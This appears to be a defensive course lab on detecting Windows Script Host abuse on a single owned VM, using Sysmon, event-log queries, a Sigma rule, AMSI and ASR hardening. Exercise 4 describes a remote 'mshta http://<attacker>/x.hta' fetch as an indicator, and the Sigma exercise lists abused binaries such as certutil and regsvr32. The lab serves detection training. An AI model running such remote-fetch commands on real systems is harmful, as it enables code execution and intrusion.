# Lab: Detecting Windows Script Host abuse on your own VM (local & inert only)

Course: PEN-300 (Evasion Techniques and Breaching Defenses) · Module 03 · Level 300 (OSEP)

## Goal

Become the **defender** for the JScript/WSH vector. On a single Windows VM **you own**, you will stand
up endpoint telemetry (Sysmon + the built-in logs), run a set of deliberately **benign, inert**
script-host demonstrators that you author, and then **build and validate detections** that *fire* on
them: a Sysmon configuration that captures the right events, event-log queries, a Sigma-style rule for
the script-host → shell relationship, and confirmation that **AMSI** catches a known test string inside
a `.js`. You finish by applying a mitigation (disable WSH / an ASR rule) and proving the control blocks
or audits the same demonstrator.

**Success in this lab is a detection firing or a control engaging — never a payload landing.** There is
no malware, no obfuscation, no evasion, and no second host. The only "malicious-looking" content is
Microsoft's official, harmless **AMSI test string**, which exists so AMSI can be verified safely.

> **Legal / safety boundary.** Everything runs on one local VM that you own, offline, as a standard or
> admin user you control. The scripts pop `calc.exe`, write a marker file to your `%TEMP%`, or carry the
> AMSI test string. You never download a real payload, never point `mshta` or any fetch at a system you
> do not own, never disable Defender, and never submit lab files to an online scanner. If an exercise
> asks you to launch a child process, it is always `calc.exe`.

## Requirements

- **One Windows VM you own**, snapshotted. Pin to **Windows 11 23H2** or **Windows 10 22H2** (e.g. a
  Microsoft "Windows 11 development environment" evaluation VM, or your own licensed install) in
  VirtualBox/VMware/Hyper-V. 2 vCPU, 4 GB RAM, 40 GB disk is plenty.
- **Administrator** on the VM (to install Sysmon and set policy) and the ability to open an elevated
  PowerShell.
- **Microsoft Defender** present and real-time protection **on** (needed for the AMSI and ASR exercises).
  Confirm with `Get-MpComputerStatus`. Do not install a third-party AV for this lab — it can put Defender
  into passive mode and silence ASR/AMSI.
- **Sysmon v15.15** (Sysinternals) and a pinned Sysmon configuration (SwiftOnSecurity `sysmon-config` or
  Olaf Hartong's modular config, referenced by a fixed tag/commit). Download these **once** to the VM;
  after that the lab is fully offline.
- Built-in **PowerShell 5.1** and **Event Viewer**. Optional: a Kali host with `sigma`/`sigmac` to
  compile your rule — otherwise read the compiled query provided in `answers/`.
- A text editor on the VM and a working file, **`wshlab.md`**, for your findings and the rules you write.

> **Honesty about scope.** ASR and AMSI require Microsoft Defender as the active AV; their exact event
> IDs and behaviour track your Defender platform/signature version (record it with `Get-MpComputerStatus`
> at the start). WDAC/AppLocker and disabling WSH are OS-level and reproduce cleanly. Because you create
> files locally they carry no Mark of the Web, so SmartScreen/"downloaded content" ASR conditions will
> not trigger unless you set the `Zone.Identifier` stream yourself (Exercise 7 shows how). None of this
> blocks the lab; it just means your event IDs may differ by a digit — the *reasoning* is what matters.

## Setup

Take a clean VM snapshot first so you can roll back. Then, in an **elevated PowerShell** on the VM:

```powershell
# 1. Create a working directory for the lab (user-writable path, like a real lure would use)
New-Item -ItemType Directory -Force "$env:USERPROFILE\wsh-lab" | Out-Null
Set-Location "$env:USERPROFILE\wsh-lab"

# 2. Install Sysmon with your pinned config (adjust paths to where you downloaded them)
.\Sysmon64.exe -accepteula -i .\sysmonconfig.xml

# 3. Confirm telemetry is live and record your baseline
Get-Service Sysmon64 | Format-Table -Auto
Get-MpComputerStatus | Select AMRunningMode, RealTimeProtectionEnabled, AMProductVersion, AntivirusSignatureVersion
```

Author the three **benign** demonstrators into the working directory exactly as below (type them; they
are short on purpose). Each is inert — a marker, a calculator, a dialog.

`marker.js`:

```javascript
// BENIGN lab demonstrator — writes a timestamped marker file and exits.
var sh  = new ActiveXObject("WScript.Shell");
var fso = new ActiveXObject("Scripting.FileSystemObject");
var p   = sh.ExpandEnvironmentStrings("%TEMP%") + "\\wsh_lab_marker.txt";
var f   = fso.CreateTextFile(p, true);
f.WriteLine("WSH JScript ran as " + sh.ExpandEnvironmentStrings("%USERNAME%") + " at " + new Date());
f.Close();
```

`calc_demo.js`:

```javascript
// BENIGN lab demonstrator — launches the calculator so you can watch the process tree.
new ActiveXObject("WScript.Shell").Run("calc.exe", 1, false);
```

`marker.hta`:

```html
<!-- BENIGN lab demonstrator — shows a dialog and closes. Run: mshta marker.hta -->
<html><head><HTA:APPLICATION ID="lab" SCANNING="no"></head>
<body><script language="JScript">
  new ActiveXObject("WScript.Shell").Popup("HTA ran via mshta as the user", 3, "lab", 64);
  window.close();
</script></body></html>
```

Setup diagram — one VM, no network:

```
  Your Windows VM (snapshotted, offline)
  +-----------------------------------------------------------------------+
  |  %USERPROFILE%\wsh-lab\                                                |
  |    marker.js  calc_demo.js  marker.hta   (benign, you authored them)  |
  |                                                                       |
  |  wscript.exe / cscript.exe / mshta.exe  --run-->  events              |
  |                                                                       |
  |  Sysmon64 (v15.15 + pinned config)  --> Microsoft-Windows-Sysmon/Op   |
  |  Microsoft Defender (AMSI, ASR)     --> Defender Operational log      |
  |  PowerShell / Event Viewer / wevtutil  <-- you query these            |
  +-----------------------------------------------------------------------+
     No second host. No internet. No real payload. Detections are the goal.
```

## Exercises

Work in order; each builds on the last. Record every finding, query, and rule in `wshlab.md`. **Do not
open `answers/` until you have attempted all seven.** "Success condition" is how you know you are done.

### Exercise 1 — Stand up and prove the telemetry

- Install Sysmon with the pinned config and confirm the service is running and logging.
- Launch any harmless process (e.g. `notepad.exe`) and find its **Sysmon Event ID 1** (process create).
- **Success condition:** `wshlab.md` shows the Sysmon service running, your pinned Sysmon + Defender
  versions from `Get-MpComputerStatus`, and the full EID 1 record for `notepad.exe` including
  `ParentImage` and `CommandLine`.

### Exercise 2 — Capture the script-host execution

- Run `cscript //nologo marker.js`. Confirm `%TEMP%\wsh_lab_marker.txt` was created (the inert effect).
- Find the Sysmon EID 1 for the script host and read its fields.
- **Success condition:** `wshlab.md` contains the marker file's contents **and** the EID 1 record showing
  `Image` ending in `cscript.exe`, the `CommandLine` containing `marker.js`, and the `ParentImage`
  (identify whether it was `powershell.exe`, `cmd.exe`, or `explorer.exe`). State in one line why the
  command line and parent matter more than the script's body.

### Exercise 3 — Detect the loud signal: script host spawns a child

- Run `wscript calc_demo.js` and watch `calc.exe` appear.
- In Sysmon, find the EID 1 where the **parent** is a script host and the **child** is `calc.exe`.
- **Success condition:** `wshlab.md` shows the EID 1 with `ParentImage` ending in `wscript.exe` and
  `Image` ending in `calc.exe`, plus a one-sentence explanation of why this parent/child relationship is
  detectable even if the script text were fully obfuscated.

### Exercise 4 — The `mshta` case

- Run `mshta marker.hta`; dismiss the dialog.
- Find `mshta.exe` in Sysmon EID 1. Then reason about the *remote* form: what would the `CommandLine`
  look like if an attacker ran `mshta http://<attacker>/x.hta`, and which Sysmon event (besides EID 1)
  would that add? **Do not actually fetch anything** — describe it.
- **Success condition:** `wshlab.md` shows the `mshta.exe` EID 1 record, and a written note stating (a)
  the indicator "`mshta.exe` with an `http`/`https` argument" and (b) that a remote fetch would also
  produce a Sysmon **EID 3** (network connect) from `mshta.exe`.

### Exercise 5 — Write an event-log query that returns your test events

- Write a `Get-WinEvent` (or `wevtutil`/XPath) query against the Sysmon Operational log that returns
  **only** EID 1 events where the image **or** parent image is a script host (`wscript.exe`,
  `cscript.exe`, `mshta.exe`). Save the query in `wshlab.md`.
- **Success condition:** running your query returns the events from Exercises 2–4 and excludes unrelated
  processes (e.g. the `notepad.exe` from Exercise 1 unless it was a script-host child). Paste the query
  and its result.

### Exercise 6 — Confirm AMSI catches a known-bad string in a script

- Create `amsi_test.js` containing **only** a JScript statement that assigns Microsoft's official AMSI
  test string
  (`AMSI Test Sample: 7e72c3ce-861b-4339-8740-0ac1484c1386`) to a variable. This string is benign; it
  exists solely so AMSI can be verified. Attempt to run it with `cscript amsi_test.js`.
- Observe that Defender blocks it, then find the detection in the Defender Operational log.
- **Success condition:** `wshlab.md` shows the script being **blocked/stopped** (not executed) and the
  corresponding Microsoft Defender AMSI detection event (around Event ID 1116/1117), with one sentence on
  why AMSI sees the content even though the file is on disk and could have been obfuscated.

### Exercise 7 — Capstone: author a Sigma rule, then harden and re-test

Do all three parts and write a short detection+hardening report.

1. **Author a detection.** Write a Sigma rule (`wsh_child.yml`) for *a script host
   (`wscript`/`cscript`/`mshta`) that is the parent of a shell/LOLBin* (`powershell.exe`, `cmd.exe`,
   `rundll32.exe`, `regsvr32.exe`, `certutil.exe`). Compile it to a PowerShell/`Get-WinEvent` query
   (with `sigmac -t powershell`, or adapt the query from Exercise 5) and prove it **fires** against a
   fresh run of `calc_demo.js` *modified for this test only* to launch `cmd.exe /c exit` instead of
   `calc.exe` (still inert).
2. **Harden.** Choose and apply **one** control, then re-run `marker.js`:
   - *Disable WSH:* set `HKCU\Software\Microsoft\Windows Script Host\Settings\Enabled = 0` and re-run
     `cscript marker.js`; **or**
   - *ASR in audit then block:* enable *Block execution of potentially obfuscated scripts* and *Block
     JavaScript or VBScript from launching downloaded executable content* with `Add-MpPreference` in
     **AuditMode**, re-run, find the ASR audit event, then switch to block.
   - (Optional MOTW realism: set the `Zone.Identifier` ADS on a copy of `marker.js`
     — `Set-Content marker_dl.js:Zone.Identifier` with `[ZoneTransfer]`/`ZoneId=3` — to make it look
     downloaded before testing a "downloaded content" ASR rule.)
3. **Report.** In `wshlab.md`, write a short defender's report: for each demonstrator
   (`marker.js`, `calc_demo.js`, `marker.hta`, `amsi_test.js`) state which detection caught it and which
   mitigation would have prevented it, and map the techniques to **MITRE ATT&CK** (at least **T1059.007**,
   **T1218.005**, and one of **T1027 / T1105**). Close with one paragraph on layered mitigation.

- **Success condition:** your Sigma-derived query **fires** on the `cmd.exe` run and does **not** match
  the earlier `notepad.exe` event; the chosen control visibly **blocks** (`Enabled=0` → "Windows Script
  Host access is disabled on this machine") or **audits** (an ASR event appears) the re-run; and
  `wshlab.md` contains the per-demonstrator detection/mitigation table, the ATT&CK mappings, and the
  layered-mitigation paragraph.

## Teardown

```powershell
# Re-enable WSH if you disabled it
Set-ItemProperty "HKCU:\Software\Microsoft\Windows Script Host\Settings" Enabled 1 -ErrorAction SilentlyContinue

# Return ASR rules to their prior state (disable the two you set, or re-apply your baseline)
# Add-MpPreference -AttackSurfaceReductionRules_Ids <GUID> -AttackSurfaceReductionRules_Actions Disabled

# Remove Sysmon and the lab artifacts
.\Sysmon64.exe -u
Remove-Item "$env:TEMP\wsh_lab_marker.txt" -ErrorAction SilentlyContinue
```

The cleanest reset is to **restore the pre-lab VM snapshot**. Keep `wshlab.md` and your `wsh_child.yml`
rule — those are your deliverables.
